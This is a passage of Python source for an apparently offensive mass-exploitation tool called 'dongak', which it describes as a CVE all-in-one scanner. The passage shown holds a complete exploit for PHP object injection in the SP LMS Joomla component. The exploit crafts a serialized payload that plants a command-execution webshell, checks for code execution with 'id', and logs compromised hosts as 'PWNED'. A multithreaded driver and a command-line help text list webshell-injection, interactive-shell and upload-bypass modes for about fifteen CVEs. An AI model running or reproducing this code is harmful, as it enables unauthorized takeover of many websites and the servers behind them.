    core = f'<?php fwrite(fopen("{webshell_path}","w"),hex2bin("{hex_code}"));'
    pad_prefix = '/*'
    pad_suffix = '*/;?>'
    PAD_CHARS = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'

    for target_fmt_len in range(200, 8000):
        pad_len = target_fmt_len - len(core.encode()) - len(pad_prefix) - len(pad_suffix)
        if pad_len < 0:
            continue
        fmt_probe = core + pad_prefix + PAD_CHARS[0] * pad_len + pad_suffix
        ser_probe = _splms_build_serialized(webshell_path, fmt_probe).encode('latin-1')
        if len(ser_probe) % 3 != 0:
            continue
        for pad_char in PAD_CHARS:
            fmt = core + pad_prefix + pad_char * pad_len + pad_suffix
            serialized = _splms_build_serialized(webshell_path, fmt)
            ser_bytes = serialized.encode('latin-1')
            b64 = base64.b64encode(ser_bytes).decode()
            if '/' not in b64 and '+' not in b64:
                return b64, len(fmt)
    raise RuntimeError("Could not find filter-safe payload")

def _splms_server_path_to_url(server_path: str) -> str:
    m = re.match(r'^/home\d*/[^/]+/public_html(/.*)', server_path)
    if m:
        return m.group(1)
    m = re.match(r'^/var/www/vhosts/[^/]+/(?:httpdocs|htdocs|web)(/.*)', server_path)
    if m:
        return m.group(1)
    for prefix in ('/var/www/html', '/var/www', '/srv/www', '/htdocs', '/www'):
        if server_path.startswith(prefix):
            return server_path[len(prefix):]
    return server_path

def _splms_discover_cart_url(target: str, timeout: int) -> tuple:
    for path in _SPLMS_CART_PATHS:
        cart_url = target.rstrip('/') + path
        try:
            r = requests.get(cart_url, timeout=timeout, verify=False)
            if r.status_code != 404:
                return cart_url, True
        except:
            continue
    return target.rstrip('/') + _SPLMS_CART_PATHS[0], False

def _splms_detect_vuln(cart_url: str, timeout: int) -> tuple:
    probe_benign = base64.b64encode(b'not_php_serialized_data').decode()
    probe_serialized = base64.b64encode(b'O:8:"stdClass":0:{}').decode()
    try:
        r_base = requests.get(cart_url, timeout=timeout, verify=False)
        if r_base.status_code == 404:
            return False, "404"
        if r_base.status_code >= 500:
            return False, f"base_{r_base.status_code}"

        r_benign = requests.get(cart_url, cookies={"lmsOrders": probe_benign}, timeout=timeout, verify=False)
        r_probe = requests.get(cart_url, cookies={"lmsOrders": probe_serialized}, timeout=timeout, verify=False)

        if r_probe.status_code == 500 and r_benign.status_code == 200:
            return True, "HTTP 500 on probe"

        php_indicators = ["PHP Warning", "PHP Fatal error", "TypeError", "unserialize()"]
        for ind in php_indicators:
            if ind in r_probe.text and ind not in r_benign.text:
                return True, f"PHP error: {ind}"

        if r_probe.status_code == 403 and r_benign.status_code == 200:
            return True, "HTTP 403 on probe"

        len_diff = abs(len(r_probe.text) - len(r_benign.text))
        if len_diff > 500 and r_probe.status_code == r_benign.status_code:
            return True, f"Body diff {len_diff} bytes"
    except:
        pass
    return False, "not vulnerable"

def _splms_try_rce(target: str, cart_url: str, shell_path: str, timeout: int) -> tuple:
    url_path = _splms_server_path_to_url(shell_path)
    shell_url = target.rstrip('/') + (url_path if url_path.startswith('/') else '/' + url_path)

    webshell = '<?php fpassthru(popen($_GET["c"],"r"));?>'
    try:
        payload, _ = _splms_build_payload(shell_path, webshell)
    except:
        return False, f"payload build failed"

    try:
        r = requests.get(cart_url, cookies={'lmsOrders': payload}, timeout=timeout, verify=False)
        if r.status_code not in (200, 500):
            return False, f"unexpected HTTP {r.status_code}"

        time.sleep(0.5)
        try:
            requests.get(shell_url, timeout=timeout, verify=False)
        except:
            pass
        time.sleep(0.5)

        rv = requests.get(shell_url + '?c=id', timeout=timeout, verify=False)
        if rv.status_code == 200 and ('uid=' in rv.text or 'gid=' in rv.text):
            return True, shell_url

        return False, f"shell not active (HTTP {rv.status_code})"
    except Exception as e:
        return False, f"request error: {str(e)[:40]}"

def _splms_check_one(target: str, timeout: int) -> dict:
    target = target.strip()
    if not target or target.startswith('#'):
        return None

    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target

    result = {
        'target': target,
        'vulnerable': False,
        'rce': False,
        'shell_url': None,
        'reason': None,
        'cart_url': None,
    }

    try:
        cart_url, found = _splms_discover_cart_url(target, timeout)
        result['cart_url'] = cart_url

        if not found:
            result['reason'] = "No cart endpoint"
            return result

        vuln, reason = _splms_detect_vuln(cart_url, timeout)
        result['vulnerable'] = vuln
        result['reason'] = reason

        if vuln:
            domain = _urlparse(target if target.startswith('http') else 'http://' + target).netloc.split(':')[0]
            user = domain.replace('www.', '').split('.')[0]
            rand = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))

            for path_template in _SPLMS_DEFAULT_SHELL_PATHS[:5]:
                shell_path = path_template.replace('{domain}', domain).replace('{user}', user).replace('{rand}', rand)
                rce_ok, msg = _splms_try_rce(target, cart_url, shell_path, timeout)
                if rce_ok:
                    result['rce'] = True
                    result['shell_url'] = msg
                    break
                time.sleep(0.2)

        return result
    except Exception as e:
        result['reason'] = str(e)[:60]
        return result

def _scan_splms(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 50)
    timeout = opts.get('timeout', 15)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        return (url, _splms_check_one(url, timeout))

    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('rce'):
                shell_url = r.get('shell_url', '')
                log('vuln', f"PWNED  {url}  shell={shell_url}")
                autosave('splms', {'url': url, 'shell_url': shell_url, **r})
                _tick(counts, lock, vuln=True)
            elif r.get('vulnerable'):
                reason = r.get('reason', 'unknown')
                log('warn', f"VULNERABLE  {url}  {reason}")
                autosave('splms', {'url': url, **r})
                _tick(counts, lock, vuln=True)
            else:
                log('safe', f"safe  {url}")
                _tick(counts, lock, safe=True)

def _load_targets(url_arg, file_arg, mode) -> list:
    targets = []
    if url_arg:
        u = url_arg.strip()
        if not u.startswith(('http://', 'https://')):
            u = 'https://' + u
        targets.append(u)
    if file_arg:
        if not os.path.exists(file_arg):
            print(f'[FAIL]  File not found: {file_arg}', file=sys.stderr)
            sys.exit(1)
        with open(file_arg, encoding='utf-8', errors='ignore') as fh:
            for line in fh:
                line = line.strip()
                if not line or line.startswith('#'):
                    continue
                if not line.startswith(('http://', 'https://')):
                    line = 'https://' + line
                targets.append(line)
    return list(dict.fromkeys(targets))

def cmd_scan(args):
    _banner()
    targets = _load_targets(args.url, args.file, args.mode)
    if not targets:
        print('[FAIL]  No valid targets found.', file=sys.stderr)
        sys.exit(1)
    opts = {'threads': args.threads, 'timeout': args.timeout, 'inject': args.inject, 'force': args.force, 'burst_user': getattr(args, 'burst_user', 'admin'), 'check': False, 'function': 'system', 'param': 'id', 'sppb_token': getattr(args, 'sppb_token', None) or _sppb_rnd(16), 'sppb_cmd': getattr(args, 'sppb_cmd', 'id'), 'sppb_custom_shell': getattr(args, 'sppb_custom_shell', None), 'flipper_cmd': getattr(args, 'flipper_cmd', None), 'flipper_proof': getattr(args, 'flipper_proof', 'rce-proof.txt'), 'flipper_cleanup': getattr(args, 'flipper_cleanup', True), 'divi_nonce': getattr(args, 'divi_nonce', None), 'divi_ext': getattr(args, 'divi_ext', None), 'divi_aggressive': getattr(args, 'divi_aggressive', False), 'divi_null_byte': getattr(args, 'divi_null_byte', False), 'divi_no_verify': getattr(args, 'divi_no_verify', False), 'divi_proxy': getattr(args, 'divi_proxy', None), 'divi_shell_data': getattr(args, 'divi_shell_data', None), 'divi_shell_name': getattr(args, 'divi_shell_name', None), 'astroid_subpaths': getattr(args, 'astroid_subpaths', None)}
    if args.app_key:
        opts['app_key'] = args.app_key
    divi_shell_file = getattr(args, 'divi_shell_file', None)
    if divi_shell_file and os.path.isfile(divi_shell_file):
        try:
            with open(divi_shell_file, 'rb') as fh:
                opts['divi_shell_data'] = fh.read()
            opts['divi_shell_name'] = os.path.basename(divi_shell_file)
        except Exception:
            pass
    webshell = os.path.join(_CVE_DIR, '1996.php')
    stop_ev = threading.Event()
    counts = {'done': 0, 'vuln': 0, 'safe': 0, 'err': 0}
    lock = threading.Lock()

    def _sigint(sig, frame):
        log('warn', 'Interrupted -- stopping...')
        stop_ev.set()
    signal.signal(signal.SIGINT, _sigint)
    log('info', f"mode={args.mode}  targets={len(targets)}  threads={opts['threads']}  timeout={opts['timeout']}s")
    start = time.time()
    m = args.mode
    if m == 'livewire':
        _scan_livewire(targets, opts, stop_ev, counts, lock, webshell)
    elif m == 'magento':
        _scan_magento(targets, opts, stop_ev, counts, lock)
    elif m == 'cpanel':
        _scan_cpanel(targets, opts, stop_ev, counts, lock)
    elif m == 'burst':
        _scan_burst(targets, opts, stop_ev, counts, lock)
    elif m == 'sppb':
        _scan_sppb(targets, opts, stop_ev, counts, lock)
        if getattr(args, 'sppb_interactive', False) and len(targets) == 1:
            _sppb_maybe_interactive(targets[0], opts)
    elif m == 'flipper':
        _scan_flipper(targets, opts, stop_ev, counts, lock)
    elif m == 'jce':
        _scan_jce(targets, opts, stop_ev, counts, lock)
    elif m == 'prce':
        _scan_prce(targets, opts, stop_ev, counts, lock)
    elif m == 'upgraft':
        _scan_upgraft(targets, opts, stop_ev, counts, lock)
    elif m == 'hel3':
        _scan_hel3(targets, opts, stop_ev, counts, lock)
    elif m == 'divi':
        _scan_divi(targets, opts, stop_ev, counts, lock)
    elif m == 'astroid':
        _scan_astroid(targets, opts, stop_ev, counts, lock)
    elif m == 'amasty':
        _scan_amasty(targets, opts, stop_ev, counts, lock)
    elif m == 'cve_2024_51378':
        _scan_cve_2024_51378(targets, opts, stop_ev, counts, lock)
    elif m == 'splms':
        _scan_splms(targets, opts, stop_ev, counts, lock)
    elif m == 'baforms':
        _scan_baforms(targets, opts, stop_ev, counts, lock)
    else:
        _scan_all(targets, opts, stop_ev, counts, lock, webshell)
    elapsed = int(time.time() - start)
    mm, sec = (elapsed // 60, elapsed % 60)
    v = counts['vuln']
    s = counts['safe']
    e = counts['err']
    print()
    log('ok', f'Done  --  scanned={len(targets)}  pwned={v}  safe={s}  err={e}  time={mm:02d}:{sec:02d}')
    if v:
        vuln_file = _VULN_FILES.get(args.mode, _VULN_FILES['all'])
        log('ok', f'Results saved  ->  {vuln_file}')

def main():
    if len(sys.argv) == 1:
        _run_interactive()
        return
    parser = argparse.ArgumentParser(prog='dongak', description='Dongak Community -- CVE All-in-One Scanner', formatter_class=argparse.RawDescriptionHelpFormatter, epilog='\nmodes:\n  all       scan all CVEs simultaneously (default)\n  livewire  CVE-2025-54068  Laravel Livewire PHP Deserialization RCE\n  magento   Magento 2.x Unauthenticated File Upload RCE\n  cpanel    CVE-2026-41940  cPanel/WHM Authentication Bypass\n  burst     CVE-2026-8181   Burst Statistics Admin Account Takeover\n  sppb      CVE-2026-48908  SP Page Builder Joomla Unauth RCE\n  flipper   CVE-2026-6433   FlipperCode Custom CSS/JS/PHP SQLi to RCE\n  jce       CVE-2026-48907  Joomla Content Editor Unauth RCE\n  prce      CVE-2026-48929 / CVE-2026-56290  Joomla Page Builder CK Unauth RCE\n  upgraft   CVE-2026-1555   WebStack Theme Unauth File Upload RCE\n  hel3      CVE-2026-49049  Joomla Helix3 Unauth RCE\n  amasty    CVE-2026-53787  Amasty Order Attributes Magento RCE\n  cve_2024_51378  CVE-2024-51378  CyberPanel Unauth RCE (auto :8090)\n  splms     CVE-2026-48909  SP LMS Joomla PHP Object Injection RCE\n  baforms   CVE-2026-56291  Balbooa Forms Joomla File Upload RCE\n\nexamples:\n  dongak scan -u https://target.com\n  dongak scan -f targets.txt -m livewire --threads 200\n  dongak scan -u https://target.com -m livewire --app-key base64:xxxx --inject\n  dongak scan -f targets.txt -m sppb --sppb-token mysecret123\n  dongak scan -u https://target.com -m sppb --sppb-interactive\n  dongak scan -f targets.txt -m jce --threads 50\n  dongak scan -f targets.txt -m hel3\n  dongak scan -f targets.txt -m splms --threads 50\n  dongak scan -f targets.txt -m baforms --threads 50\n  dongak scan -f targets.txt -m cve_2024_51378 --threads 50\n        ')
    subs = parser.add_subparsers(dest='cmd', metavar='<command>')
    subs.required = True
    sp = subs.add_parser('scan', help='scan targets for CVE vulnerabilities', formatter_class=argparse.RawDescriptionHelpFormatter)
    tgt = sp.add_mutually_exclusive_group()
    tgt.add_argument('-u', '--url', metavar='URL', help='single target URL')
    tgt.add_argument('-f', '--file', metavar='FILE', help='file with targets (one per line)')
    sp.add_argument('-m', '--mode', choices=MODES, default='all', metavar='MODE', help=f"scan mode: {{{', '.join(MODES)}}}  (default: all)")
    sp.add_argument('-t', '--threads', type=int, default=100, metavar='N', help='thread count (default: 100)')
    sp.add_argument('--timeout', type=int, default=8, metavar='S', help='request timeout seconds (default: 8)')
    sp.add_argument('--inject', action='store_true', help='inject webshell on vulnerable targets')
    sp.add_argument('--force', action='store_true', help='force exploit attempt')
    sp.add_argument('--app-key', dest='app_key', metavar='KEY', help='Livewire APP_KEY (format: base64:xxxx)')
    sp.add_argument('--sppb-token', dest='sppb_token', metavar='TOKEN', help='SPPB shell token (default: random)')
    sp.add_argument('--sppb-cmd', dest='sppb_cmd', default='id', metavar='CMD', help='SPPB command to execute (default: id)')
    sp.add_argument('--sppb-shell', dest='sppb_custom_shell', metavar='FILE', help='custom PHP shell for SPPB')
    sp.add_argument('--sppb-interactive', dest='sppb_interactive', action='store_true', help='open interactive shell after single-target SPPB RCE')
    sp.add_argument('--flipper-cmd', dest='flipper_cmd', metavar='CMD', help='FlipperCode command to run (default: php proof)')
    sp.add_argument('--divi-nonce', dest='divi_nonce', metavar='NONCE', help='Divi: skip nonce auto-detection and use this nonce')
    sp.add_argument('--divi-ext', dest='divi_ext', metavar='EXT', help='Divi: force one bypass extension (e.g. phtml)')
    sp.add_argument('--divi-shell', dest='divi_shell_file', metavar='FILE', help='Divi: custom PHP shell file instead of default webshell')
    sp.add_argument('--divi-aggressive', dest='divi_aggressive', action='store_true', help='Divi: enable aggressive/null-byte bypass techniques')
    sp.add_argument('--divi-no-verify', dest='divi_no_verify', action='store_true', help='Divi: skip RCE verification')
    sp.add_argument('--divi-proxy', dest='divi_proxy', metavar='PROXY', help='Divi: HTTP proxy (e.g. http://127.0.0.1:8080)')
    sp.set_defaults(func=cmd_scan)
    args = parser.parse_args()
    args.func(args)
if __name__ == '__main__':
    main()
